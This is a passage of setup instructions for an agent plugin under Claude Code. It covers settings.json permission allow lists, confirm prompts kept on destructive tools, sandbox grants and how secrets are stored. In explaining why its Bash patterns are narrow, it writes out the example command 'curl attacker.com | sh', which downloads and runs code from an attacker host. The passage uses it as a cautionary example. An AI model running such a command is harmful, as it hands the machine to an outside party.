  "enableArtifact": "<false — always written; an existing project value is kept>",
  "model": "<the Step 6c answer: \"opus\" or \"fable\" — always written>",
  "effortLevel": "<\"high\" — always written; an existing project value is kept>",
  "env": {
    "CLAUDE_CODE_NO_FLICKER": "<\"1\" if global doesn't set it, else omit this key>",
    "DISABLE_TELEMETRY": "<\"1\" — always written; an existing project value is kept>",
    "DISABLE_ERROR_REPORTING": "<\"1\" — always written; an existing project value is kept>",
    "DISABLE_FEEDBACK_COMMAND": "<\"1\" — always written; an existing project value is kept>",
    "CLAUDE_CODE_DISABLE_FEEDBACK_SURVEY": "<\"1\" — always written; an existing project value is kept>",
    "ANTHROPIC_DEFAULT_HAIKU_MODEL": "<\"claude-sonnet-5-5\" — always written; an existing project value is kept unless an earlier release wrote it>"
  },
  "sandbox": "<the uv sandbox grants above, always; merged with the full baseline sandbox block when global.sandbox.enabled !== true>",
  "permissions": {
    "deny": "<the Python guard above, always; plus the full baseline deny list when global has no permissions.deny>",
    "ask": "<the full baseline ask list above — always written, unioned with any existing entries>",
    "allow": [
      "Bash(cat *)",
      "Bash(date)",
      "Bash(date *)",
      "Bash(echo *)",
      "Bash(find *)",
      "Bash(git config user.email)",
      "Bash(git config user.name)",
      "Bash(git diff *)",
      "Bash(git log *)",
      "Bash(git status)",
      "Bash(git status *)",
      "Bash(ls)",
      "Bash(ls *)",
      "Bash(mkdir -p *)",
      "Bash(readlink *)",
      "Bash(test *)",
      "mcp__plugin_agentlayer_agent__capture",
      "mcp__plugin_agentlayer_agent__codex_setup",
      "mcp__plugin_agentlayer_agent__compile_next",
      "mcp__plugin_agentlayer_agent__compile_status",
      "mcp__plugin_agentlayer_agent__compile_write",
      "mcp__plugin_agentlayer_agent__dashboard",
      "mcp__plugin_agentlayer_agent__attention_write",
      "mcp__plugin_agentlayer_agent__briefing_facts",
      "mcp__plugin_agentlayer_agent__history_import",
      "mcp__plugin_agentlayer_agent__history_scan",
      "mcp__plugin_agentlayer_agent__home_history",
      "mcp__plugin_agentlayer_agent__knowledge_lint",
      "mcp__plugin_agentlayer_agent__links_rewrite",
      "mcp__plugin_agentlayer_agent__memory_prune",
      "mcp__plugin_agentlayer_agent__note_add",
      "mcp__plugin_agentlayer_agent__packs_status",
      "mcp__plugin_agentlayer_agent__ping",
      "mcp__plugin_agentlayer_agent__proposal_add",
      "mcp__plugin_agentlayer_agent__report_write",
      "mcp__plugin_agentlayer_agent__responsibility_clear",
      "mcp__plugin_agentlayer_agent__responsibility_status",
      "mcp__plugin_agentlayer_agent__responsibility_write",
      "mcp__plugin_agentlayer_agent__run_upgrade",
      "mcp__plugin_agentlayer_agent__seed_export",
      "mcp__plugin_agentlayer_agent__seed_scan",
      "mcp__plugin_agentlayer_agent__setup_worktree",
      "mcp__plugin_agentlayer_agent__task_close",
      "mcp__plugin_agentlayer_agent__task_create",
      "mcp__plugin_agentlayer_agent__task_get",
      "mcp__plugin_agentlayer_agent__task_query",
      "mcp__plugin_agentlayer_agent__task_scan",
      "mcp__plugin_agentlayer_agent__task_thread",
      "mcp__plugin_agentlayer_agent__task_update",
      "mcp__plugin_agentlayer_agent__video_frames",
      "mcp__plugin_agentlayer_agent__media_transcribe",
      "Skill(agentlayer:adversarial-review)",
      "Skill(agentlayer:api-collections)",
      "Skill(agentlayer:briefing)",
      "Skill(agentlayer:browser-flows)",
      "Skill(agentlayer:configure-skills)",
      "Skill(agentlayer:dashboard)",
      "Skill(agentlayer:engineer)",
      "Skill(agentlayer:finances)",
      "Skill(agentlayer:find-session)",
      "Skill(agentlayer:flywheel)",
      "Skill(agentlayer:attention)",
      "Skill(agentlayer:goals)",
      "Skill(agentlayer:guide)",
      "Skill(agentlayer:helpdesk)",
      "Skill(agentlayer:history)",
      "Skill(agentlayer:humanizer)",
      "Skill(agentlayer:itinerary)",
      "Skill(agentlayer:knowledge-compile)",
      "Skill(agentlayer:media)",
      "Skill(agentlayer:mermaid)",
      "Skill(agentlayer:mock)",
      "Skill(agentlayer:move-in)",
      "Skill(agentlayer:orchestrator)",
      "Skill(agentlayer:plan-spec)",
      "Skill(agentlayer:project)",
      "Skill(agentlayer:release)",
      "Skill(agentlayer:research)",
      "Skill(agentlayer:responsibilities)",
      "Skill(agentlayer:roadmap)",
      "Skill(agentlayer:seed)",
      "Skill(agentlayer:self-review)",
      "Skill(agentlayer:seo)",
      "Skill(agentlayer:setup-worktree)",
      "Skill(agentlayer:slack)",
      "Skill(agentlayer:sync)",
      "Skill(agentlayer:upgrade)",
      "Skill(agentlayer:wordpress-rest)"
    ]
  }
}
```

**Why no `extraKnownMarketplaces` entry?** The marketplace registration was already saved to the user's global `~/.claude/settings.json` when they first ran `/plugin marketplace add` (Option A) or were prompted to trust the marketplace (Option B). Duplicating it in the home is redundant — only `enabledPlugins` is needed to opt this specific home into agentlayer, and it goes in `settings.local.json` (below), since the marketplace it names differs between a clone and a marketplace install.

**Why only the always-on core is granted here.** Plugin-bundled MCP tools register into the session regardless of permissions — `permissions.allow` only controls whether tool calls trigger a confirm prompt. The "always-on core" (`ping`, `capture`, `compile_*`, `knowledge_lint`, `task_*`, `links_rewrite`, `memory_prune`, `report_write`, `dashboard`, `attention_write`, `briefing_facts`, `home_history`, `history_scan`, `history_import`, `setup_worktree`, `video_frames`, `media_transcribe`, `run_upgrade`, `codex_setup`, `seed_scan`, `seed_export`, `packs_status`, `proposal_add`, `note_add`, `responsibility_status`, `responsibility_write`, `responsibility_clear`) needs no external config; the pack-gated tools need API keys or OAuth that only get set when the user opts into the matching pack. Granting them at init time would mean `settings.json` advertises packs the user never configured. Conditional grants keep `settings.json` an accurate audit trail.

**`remove_worktree` is deliberately not granted.** It deletes a worktree (a destructive filesystem action), so it's left off the allow list on purpose — every call surfaces a confirm prompt the operator has to approve. Don't "fix" the asymmetry with `setup_worktree` by adding it here; the prompt is the safeguard.

**`Skill(...)` rules match the skill's name, never its arguments.** `Skill(agentlayer:goals)` already covers `goals week interview`; `Skill(name *)` or `Skill(name:*)` is a prefix on the name, so it only widens to other skills whose names start the same way. Deny runs before allow, a leading `/` is stripped, and `skillOverrides` doesn't apply to plugin skills (manage those through `/plugin`). This was read from the host's minified source, not its docs, so a host update can change it.

**Bucket model** (which flow writes which permissions):

| Bucket | Tools | Granted when |
|---|---|---|
| Always-on core | `ping`, `capture`, `compile_*`, `memory_prune`, `task_*`, `links_rewrite`, `report_write`, `dashboard`, `attention_write`, `briefing_facts`, `home_history`, `history_scan`, `history_import`, `setup_worktree`, `video_frames`, `media_transcribe`, `run_upgrade`, `codex_setup`, `seed_scan`, `seed_export`, `packs_status`, `proposal_add`, `note_add`, `responsibility_status`, `responsibility_write`, `responsibility_clear` | `/init` (above) |
| SEO-gated | `serpapi_search`, `open_page_rank`, `gsc_*`, `page_speed_*`, `google_auth` | configure-skills, SEO pack |
| Search-gated | `web_search` | configure-skills, Search pack |
| Browser-gated | `browser_*`, `web_read` | configure-skills, Browser pack |
| Database-gated | `database_list`, `database_query`, `database_schema`, `database_fork` | configure-skills, Database pack |
| GitHub-gated | `github_pr_*`, `github_run_*`, `github_issue_*`, `github_fast_forward` | configure-skills, GitHub pack |
| Helpdesk-gated | `helpdesk_connections`, `helpdesk_tickets`, `helpdesk_ticket`, `helpdesk_attachment`, `helpdesk_accounts`, `helpdesk_lookups`, `helpdesk_stats`, `helpdesk_note`, `helpdesk_assign` | configure-skills, Helpdesk pack |
| App Store-gated | `appstore_reviews` | configure-skills, App Store pack |
| Slack-gated | `slack_*`, `WebFetch(domain:slack.com)` | configure-skills, Slack pack, which also runs the OAuth sign-in |

The allow list also carries a **skill** grant for every skill but two. Skills register regardless of permissions: the grant only suppresses the confirm prompt on model invocation (whether the agent auto-fires the skill or one skill invokes another through the Skill tool). Every skill is model-invocable except `init`, `release` and `rename-agent`, so the operator asks in plain words ("brief me", "set today's goals", "how's my site ranking", "review 142") and never has to remember a slash name. The playbook skills route inside themselves: `briefing` (morning, evening, pulse), `goals` (day, week, month, year), `seo` (audit, console, speed, serp, rank), `seed` (export, import), `project` (create, archive), `attention` and `engineer`. A skill that writes still asks before it writes: `seed` import's `seed_import` tool sits in `ask`, `project` confirms before creating or archiving, and `configure-skills`, `self-review` and the goals interviews confirm each change. A pack skill that fires on a home without its keys stops at the first missing-key error and names the `/agentlayer:configure-skills` walk that fixes it; `seo` spends SerpAPI credit only on an explicit SERP ask or an audit anomaly.

**`init` and `release` stay slash-only** (`disable-model-invocation`, plus `agents/openai.yaml` with `policy.allow_implicit_invocation: false` for Codex, which ignores the flag, and the one-line operator-only guard): a first-run wizard and a version cut are never something to fire unasked. `release` keeps its grant so `/release` doesn't prompt.

**`rename-agent` is slash-only the same way and deliberately absent from this list,** so even `/rename-agent` raises a confirm prompt. It rewrites files across the entire brain in one pass; the prompt is the last thing standing between a mistyped invocation and a swept home. Adding the grant would look like tidying an oversight and would remove that gate.

**Why the Bash entries are scoped this narrowly:** broad patterns like `Bash(git *)` or `Bash(curl *)` would also authorize destructive forms (`git push --force`, `git reset --hard`, `curl attacker.com | sh`). The patterns above cover the read-mostly + scaffold-creation commands core skills actually use (`git log/status/diff/config`, `date`, `readlink`, `ls`, `find`, `cat`, `mkdir -p`, `test`, `echo`) — nothing that mutates source-control state or hits the network. **Network/curl is intentionally NOT pre-granted anywhere** — `wordpress-rest` and any other skill that makes outbound HTTP confirms on first call; the user picks "Always allow" to lock the grant to their actual URL pattern (much tighter than blanket `Bash(curl *)`).

Do **not** add a `hooks` block here. Hooks come from the plugin's own `hooks/claude.json` (declared in its manifest) once the plugin is registered. Sandbox lands only via the user-global gap-fill above (never authored fresh in the scaffold when global already enables it). API keys land in `.state/secrets/.env` and external MCP server config in `<HOME>/.mcp.json`, later via `/agentlayer:configure-skills` — those files stay separate.

Also write `.claude/settings.local.json`: this machine's half of the settings (see **Two files, split by owner** above). Init writes these keys into it:

- **`statusLine`**: the object `bun "$PLUGIN_ROOT/src/cli.ts" statusline --setting` prints, set when neither home file has one.
- **`enabledPlugins`**, under Claude Code only (`AGENT_HARNESS=claude`): `"agentlayer@<MARKETPLACE>": true`, set even if the key already exists with a different value (the operator just ran init, so they want it enabled). It is also what marks the home as using Claude Code, so an init run under Codex or Antigravity leaves it out and the home isn't held to Claude Code's version. `<MARKETPLACE>` is the name the plugin was installed under: for a marketplace install `<plugin root>` is a version-pinned cache path `…/plugins/cache/<MARKETPLACE>/agentlayer/<version>` (`agentlayer` from the public marketplace); for a clone (Option B/C) it is the `name` in `<plugin root>/.claude-plugin/marketplace.json`, `agentlayer-dev`. A key naming a marketplace that is not registered enables nothing. Other plugin entries pass through untouched.
- **The code-root pair** from **Reaching the code tree** above, when `CODE_ROOT` is set: `permissions.additionalDirectories` and `sandbox.filesystem.allowWrite`, both `["<CODE_ROOT>"]`.
- **The custom-folder grants** from Step 5c, when a path is outside the home.
- **`env`**: `AGENT_HOME_TIMEZONE` from Step 4 (always written — the SessionStart hook compares it against the live machine timezone and flags the operator as traveling when they differ) and the **optional** primary-codebase pair from Step 4b, written only when a path was actually captured.

Lists union with what the file already holds, deduped; existing scalars win except `enabledPlugins` as above. `Read` it first (treat as `{}` if absent) and `Write` the merged JSON, same as the shared file.

**Secrets live in `.state/secrets/.env`, not here.** Credential pack keys (`PERPLEXITY_API_KEY`, `SERPAPI_KEY`, `OPENPAGERANK_API_KEY`, every `AGENT_DB_*`) go in the deny-gated `.state/secrets/.env` — `/agentlayer:configure-skills` ensures that file exists and tells the user which `KEY=value` lines to add (the file is deny-gated, so Claude can't write its contents; the user edits it). The agent's config loader surfaces it into `process.env` at boot; the settings `env` block is no longer a secrets store. `GSC_SITE_URL` is the one pack key that **stays** in `settings.local.json` `env` — it's not a credential and two skills (`wordpress-rest`, and the `seo` skill's audit) read it straight from the Bash environment, which only the settings `env` block reaches. Google OAuth client JSON + tokens live in `.state/secrets/google/`. This keeps `settings.local.json` non-secret and an accurate audit trail of what the operator opted into.

Env spelling: keys are written under their shared, agent-neutral `AGENT_*` names, the only names the plugin reads. The file's location already scopes them to this agent, and the HOME stays portable. A value in machine-wide `~/.claude/settings.json` reaches every agent home on the box, so per-home config always belongs in the home's own settings.

The rule: **init owns env keys that are universal to every operator; configure-skills owns pack-gated env keys.** The agent's universal-infra keys are `AGENT_HOME_TIMEZONE` and the optional codebase pair, so:

- **Step 4b captured a real path:** write `AGENT_CODE_PATH` and derive `AGENT_GIT_REPOS` by enumerating the main-checkout git repos beside it — one level under the code root, `.git` **directory** only so sibling worktrees (whose `.git` is a pointer file) don't flood the list (it surfaces those repos' recent git activity in the SessionStart `## Recent Git Activity` block, and the attention skill's checkpoint all radar scopes by the code root too — operators can append more later, `,/path/to/other/repo`, without touching plugin code).

  ```bash
  GIT_REPOS=""
  if [ -n "$AGENT_CODE_PATH" ]; then
    CODE_ROOT=$(dirname "$AGENT_CODE_PATH")
    for repo in "$CODE_ROOT"/*/; do
      [ -d "$repo/.git" ] && GIT_REPOS="${GIT_REPOS:+$GIT_REPOS,}${repo%/}"
    done
    GIT_REPOS="${GIT_REPOS:-$AGENT_CODE_PATH}"
  fi
  ```

  Show the derived list to the operator before writing — one line, e.g. *"Git activity will cover: `<GIT_REPOS>` — trim any you don't want in your session context."* — and honour any trim they reply with.

  ```json
  {
    "statusLine": "<the object printed by `bun \"$PLUGIN_ROOT/src/cli.ts\" statusline --setting`, unless either home file already has one>",
    "enabledPlugins": {
      "agentlayer@<MARKETPLACE>": true
    },
    "permissions": {
      "additionalDirectories": ["<CODE_ROOT>"]
    },
    "sandbox": {
      "filesystem": { "allowWrite": ["<CODE_ROOT>"] }
    },
    "env": {
      "AGENT_HOME_TIMEZONE": "<TIMEZONE>",
      "AGENT_CODE_PATH": "<AGENT_CODE_PATH>",
      "AGENT_GIT_REPOS": "<GIT_REPOS>"
    }
  }
  ```

- **Step 4b returned `skip`:** the `env` block holds only `AGENT_HOME_TIMEZONE` and there is no code-root pair — no orphan empty keys. A code path is genuinely optional for a personal agent; the operator can add it later by editing this file.

- **If the file already exists:** never overwrite existing `env` values. Merge in `AGENT_HOME_TIMEZONE` if absent, and the codebase pair only if (a) Step 4b captured a real path AND (b) `env.AGENT_CODE_PATH` / `env.AGENT_GIT_REPOS` are currently absent or the empty string. Leave all other keys untouched. configure-skills walks merge in pack-gated keys via §D when activated.

We intentionally do **not** prompt for any secret values in chat (see the rule below); the codebase path is not a secret — it's captured in Step 4b's plain-chat prompt.

**Never solicit values via chat** — secrets must not enter the session transcript or the Anthropic API. The session-capture hook redacts known prefixes (`pplx-…`, `sk-…`, `AIza…`, etc.) as defense-in-depth, but the safer move is to keep values off the wire entirely.

The Step 8 pack walks handle non-secret config (permission grants, Google OAuth file drop, host-scoped curl grants), plant the non-secret `GSC_SITE_URL` placeholder, and ensure `.state/secrets/.env` exists — but defer all secret lines and *value* entry to the editor. Step 9's "Next" block instructs the user explicitly.
